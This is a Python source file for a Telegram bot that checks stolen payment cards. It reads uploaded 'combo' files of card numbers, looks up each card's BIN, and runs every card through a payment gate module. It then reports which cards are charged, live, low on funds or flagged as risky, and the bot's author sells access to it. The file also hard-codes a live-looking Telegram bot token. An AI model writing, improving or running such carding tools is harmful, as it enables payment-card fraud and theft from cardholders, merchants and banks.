import requests
import telebot, time, json
from telebot import types
from gate import Tele
import os
from requests.exceptions import ReadTimeout, ConnectionError

token = '8581371037:AAGI2QSd0jGxVwcBBA517I0I5BjkVVegojc'
bot = telebot.TeleBot(token, parse_mode="HTML")

# Allowed user IDs list - Add your chat IDs here
ALLOWED_CHAT_IDS = [
    '8013218328'    # Original ID      # Second ID (replace with actual ID)     # Third ID (replace with actual ID)
    # Add more IDs as needed
]

def is_user_allowed(chat_id):
    """Check if user is allowed to use the bot"""
    return str(chat_id) in ALLOWED_CHAT_IDS

def edit_message_safe(bot, chat_id, message_id, text, reply_markup=None, max_retries=3):
    """Safe message editing with retry mechanism"""
    for attempt in range(max_retries):
        try:
            bot.edit_message_text(
                chat_id=chat_id, 
                message_id=message_id, 
                text=text,
                reply_markup=reply_markup,
                timeout=30
            )
            return True
        except (ReadTimeout, ConnectionError) as e:
            if attempt < max_retries - 1:
                time.sleep(2)
            else:
                print(f"Failed to edit message after {max_retries} attempts: {e}")
                return False
        except Exception as e:
            print(f"Unexpected error editing message: {e}")
            return False
    return False

def send_message_safe(bot, chat_id, text, reply_to_message_id=None, max_retries=3):
    """Safe message sending with retry mechanism"""
    for attempt in range(max_retries):
        try:
            if reply_to_message_id:
                bot.send_message(
                    chat_id=chat_id, 
                    text=text,
                    reply_to_message_id=reply_to_message_id,
                    timeout=30
                )
            else:
                bot.send_message(
                    chat_id=chat_id, 
                    text=text,
                    timeout=30
                )
            return True
        except (ReadTimeout, ConnectionError) as e:
            if attempt < max_retries - 1:
                time.sleep(2)
            else:
                print(f"Failed to send message after {max_retries} attempts: {e}")
                return False
        except Exception as e:
            print(f"Unexpected error sending message: {e}")
            return False
    return False

def create_progress_bar(percentage, length=20):
    """Create a visual progress bar"""
    filled = int(length * percentage // 100)
    empty = length - filled
    return '█' * filled + '░' * empty

@bot.message_handler(commands=["start"])
def start(message):
    if not is_user_allowed(message.chat.id):
        send_message_safe(bot, message.chat.id, "🚫 You cannot use the bot to contact developers to purchase a bot subscription@minkhant8792")
        return
    send_message_safe(bot, message.chat.id, "📁 Send the combo file now")

@bot.message_handler(content_types=["document"])
def main(message):
    if not is_user_allowed(message.chat.id):
        send_message_safe(bot, message.chat.id, "🚫 You cannot use the bot to contact developers to purchase a bot subscription@minkhant8792")
        return
    
    # Initialize counters
    dd = 0
    ch = 0
    ccn = 0
    cvv = 0
    lowfund = 0
    risk = 0
    ko = None
    
    try:
        # Get file info
        file_name = message.document.file_name
        
        # Initial message
        sent_msg = bot.reply_to(message, "🔄 <b>INITIALIZING CHECKER...</b>")
        ko = sent_msg.message_id
        
        # Download file
        ee = bot.download_file(bot.get_file(message.document.file_id).file_path)
        with open("combo.txt", "wb") as w:
            w.write(ee)
        
        with open("combo.txt", 'r') as file:
            lino = file.readlines()
            total = len(lino)
            
            for index, cc in enumerate(lino):
                cc = cc.strip()
                if not cc:
                    continue
                    
                # Stop file check
                current_dir = os.getcwd()
                stop_files = [f for f in os.listdir(current_dir) if f.endswith(".stop")]
                if stop_files:
                    edit_message_safe(bot, message.chat.id, ko, 
                                     "🛑 <b>PROCESS STOPPED</b>\n"
                                     "🤖 <b>BOT BY:</b>@minkhant8792")
                    for stop_file in stop_files:
                        try:
                            os.remove(stop_file)
                        except:
                            pass
                    return

                # Get bin info
                brand = 'Unknown'
                card_type = 'Unknown'
                country = 'Unknown'
                country_flag = 'Unknown'
                bank = 'Unknown'
                
                try:
                    data = requests.get('https://bins.antipublic.cc/bins/' + cc[:6], timeout=10).json()
                    brand = data.get('brand', 'Unknown')
                    card_type = data.get('type', 'Unknown')
                    country = data.get('country_name', 'Unknown')
                    country_flag = data.get('country_flag', 'Unknown')
                    bank = data.get('bank', 'Unknown')
                except:
                    pass

                # Process card
                start_time = time.time()
                try:
                    last = str(Tele(cc))
                except Exception as e:
                    print(f"API Error: {e}")
                    last = 'Your card was declined.'
                
                end_time = time.time()
                execution_time = end_time - start_time

                # Calculate progress
                progress_percent = ((index + 1) / total) * 100
                progress_bar = create_progress_bar(progress_percent)
                
                # Update progress message every 3 cards
                if index % 3 == 0 or index == total - 1:
                    current_time = time.strftime("%I:%M %p", time.localtime())
                    
                    progress_text = f"""
📁 <b>{file_name}</b>
────────────────────
<b>CHECKING :</b> <code>{cc}</code>

<b>RESPONSE :</b> {last[:30]}{'...' if len(last) > 30 else ''}
 <b>PROGRESS :</b> {progress_percent:.2f}% ({index+1}/{total})

{progress_bar}

🔥 <b>HIT :</b> {ch}
🟢<b>LIVE :</b> {cvv + ccn}
😭 <b>INSUFFICIENT :</b> {lowfund}
🎯 <b>RISK :</b> {risk}
💩 <b>DECLINED :</b> {dd}

🤖 <b>BOT BY :</b>@veenion2002
🕒 {current_time}
"""
                    
                    # Create stop button
                    mes = types.InlineKeyboardMarkup()
                    stop_btn = types.InlineKeyboardButton("🛑 STOP PROCESS", callback_data='stop')
                    mes.add(stop_btn)
                    
                    edit_message_safe(bot, message.chat.id, ko, progress_text, reply_markup=mes)

                # Process response and send result messages
                last_lower = last.lower()
                print(last_lower)
                
                # Check if "success": true exists in the response (case-insensitive)
                success_true_in_response = '"success": true' in last_lower or "'success': true" in last_lower
                
                if any(keyword in last_lower for keyword in ['thank', 'successful', 'succeeded', 'Payment Successful!', 'Donation Successful!' ,'thanks','réussi','abonnement']) or success_true_in_response:
                    ch += 1
                    result_msg = f"""
 <b>CHARGED CARD</b> 
────────────────────
<b>Card:</b> <code>{cc}</code>
<b>Status:</b> 🔥<b>Transcation was successful</b>
<b>Bin:</b> {cc[:6]} | {card_type} | {brand}
<b>Bank:</b> {bank}
<b>Country:</b> {country} {country_flag}
<b>Time:</b> {execution_time:.1f}s

🤖 <b>Bot by:</b>@minkhant8792
"""
                    send_message_safe(bot, message.chat.id, result_msg)
                
                elif 'your card does not support this type of purchase' in last_lower or 'last_lower' in last_lower:
                    cvv += 1
                    result_msg = f"""
 <b>LIVE CARD</b> 
────────────────────
<b>Card:</b> <code>{cc}</code>
<b>Status:</b> 🟢 <b>CVV LIVE</b>
<b>Bin:</b> {cc[:6]} | {card_type} | {brand}
<b>Bank:</b> {bank}
<b>Country:</b> {country} {country_flag}
<b>Time:</b> {execution_time:.1f}s

🤖 <b>Bot by:</b>@minkhant8792
"""
                    send_message_safe(bot, message.chat.id, result_msg)
                
                elif 'a little bit' in last_lower or 'repeated attempts' in last_lower:
                    risk += 1
                    result_msg = f"""
 <b>RISK CARD</b> 
────────────────────
<b>Card:</b> <code>{cc}</code>
<b>Status:</b> ⚠️ <b>RISK CARD</b>
<b>Bin:</b> {cc[:6]} | {card_type} | {brand}
<b>Bank:</b> {bank}
<b>Country:</b> {country} {country_flag}
<b>Time:</b> {execution_time:.1f}s

🤖 <b>Bot by:</b>@minkhant8792
"""
                    send_message_safe(bot, message.chat.id, result_msg)
                
                elif 'security code is incorrect' in last_lower or 'security code is invalid' in last_lower:
                    ccn += 1
                    result_msg = f"""
 <b>LIVE CARD</b> 
────────────────────
<b>Card:</b> <code>{cc}</code>
<b>Status:</b> ✅ <b>CCN LIVE</b>
<b>Bin:</b> {cc[:6]} | {card_type} | {brand}
<b>Bank:</b> {bank}
<b>Country:</b> {country} {country_flag}
<b>Time:</b> {execution_time:.1f}s

🤖 <b>Bot by:</b>@minkhant8792
"""
                    send_message_safe(bot, message.chat.id, result_msg)
                
                elif 'insufficient funds' in last_lower:
                    lowfund += 1
                    result_msg = f"""
<b>LIVE CARD</b> 
────────────────────
<b>Card:</b> <code>{cc}</code>
<b>Status:</b> 😭 <b>INSUFFICIENT FUNDS</b>
<b>Bin:</b> {cc[:6]} | {card_type} | {brand}
<b>Bank:</b> {bank}
<b>Country:</b> {country} {country_flag}
<b>Time:</b> {execution_time:.1f}s

🤖 <b>Bot by:</b>@veenion2002
"""
                    send_message_safe(bot, message.chat.id, result_msg)
                
                elif any(keyword in last for keyword in ['Verifying strong customer authentication', 'nextAction', 'nextaction', 'Action Required', 'Strong Customer Authentication', 'requires_action', 'action_required','completion','action']):
                    cvv += 1
                    result_msg = f"""
 <b>LIVE CARD</b> 
────────────────────
<b>Card:</b> <code>{cc}</code>
<b>Status:</b> ✅ <b>CVV LIVE (3D Secure)</b>
<b>Bin:</b> {cc[:6]} | {card_type} | {brand}
<b>Bank:</b> {bank}
<b>Country:</b> {country} {country_flag}
<b>Time:</b> {execution_time:.1f}s

🤖 <b>Bot by:</b>@minkhant8792
"""
                    send_message_safe(bot, message.chat.id, result_msg)
                
                else:
                    dd += 1
                
                time.sleep(3)  # Small delay between cards
                    
    except Exception as e:
        print(f"Main error: {e}")
        error_msg = f"""
❌ <b>ERROR</b>
────────────────────
<b>Error:</b> {str(e)}
🤖 <b>Bot by:</b>@veenion2002
"""
        send_message_safe(bot, message.chat.id, error_msg)
    
    # Final completion message
    if ko:
        final_stats = f"""
✅ <b>CHECKING COMPLETED</b>
────────────────────
📊 <b>FINAL STATISTICS:</b>

🔥 <b>HIT:</b> {ch}
🟢 <b>LIVE:</b> {cvv + ccn}
😭 <b>INSUFFICIENT:</b> {lowfund}
🎯 <b>RISK:</b> {risk}
💩 <b>DECLINED:</b> {dd}
📁 <b>TOTAL:</b> {total}

🤖 <b>BOT BY:</b>@minkhant8792
🕒 {time.strftime("%I:%M %p", time.localtime())}
"""
        edit_message_safe(bot, message.chat.id, ko, final_stats)

@bot.callback_query_handler(func=lambda call: call.data == 'stop')
def menu_callback(call):
    try:
        with open("stop.stop", "w") as file:
            pass
        bot.answer_callback_query(call.id, "🛑 Process stopping...")
    except Exception as e:
        print(f"Stop error: {e}")

# Start bot with error handling
if __name__ == "__main__":
    while True:
        try:
            print("🤖 Bot started successfully...")
            bot.polling(none_stop=True, timeout=30)
        except Exception as e:
            print(f"❌ Bot polling error: {e}")
            time.sleep(10)